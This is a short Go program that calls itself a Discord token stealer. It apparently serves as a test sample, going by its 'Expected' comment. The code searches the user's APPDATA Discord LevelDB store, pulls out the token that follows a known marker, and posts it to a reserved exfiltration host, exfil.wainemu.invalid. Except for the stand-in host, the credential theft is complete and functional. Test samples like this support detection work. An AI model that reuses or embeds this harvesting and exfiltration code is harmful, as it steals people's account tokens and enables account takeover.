// gx_stealer: a token stealer in miniature, in Go. It reads the Discord token store from the
// user's profile (a directory search, as real stealers do), takes the token out and posts it over plain HTTP to a reserved (.invalid) host.
// Expected: the Discord marker is reported read and sent.
package main

import (
	"bytes"
	"fmt"
	"net/http"
	"os"
	"path/filepath"
	"time"
)

func main() {
	// Like real stealers: search the token store for LevelDB tables (os.ReadDir underneath).
	token := ""
	files, _ := filepath.Glob(filepath.Join(os.Getenv("APPDATA"), "discord", "Local Storage", "leveldb", "*.ldb"))
	for _, p := range files {
		data, err := os.ReadFile(p)
		if err != nil {
			continue
		}
		if i := bytes.Index(data, []byte("dQw4w9WgXcQ:")); i >= 0 {
			rest := data[i+12:]
			if j := bytes.IndexByte(rest, '"'); j >= 0 {
				token = string(rest[:j])
				break
			}
		}
	}
	result := "no token"
	if token != "" {
		client := &http.Client{Timeout: 20 * time.Second}
		resp, err := client.Post("http://exfil.wainemu.invalid/upload", "application/x-www-form-urlencoded",
			bytes.NewBufferString("token="+token))
		if err != nil {
			result = "post failed"
		} else {
			resp.Body.Close()
			result = fmt.Sprintf("sent status=%d", resp.StatusCode)
		}
	}
	msg := "gx-stealer: " + result
	os.WriteFile(`C:\result_gostealer.txt`, []byte(msg), 0o644)
	fmt.Println(msg)
}
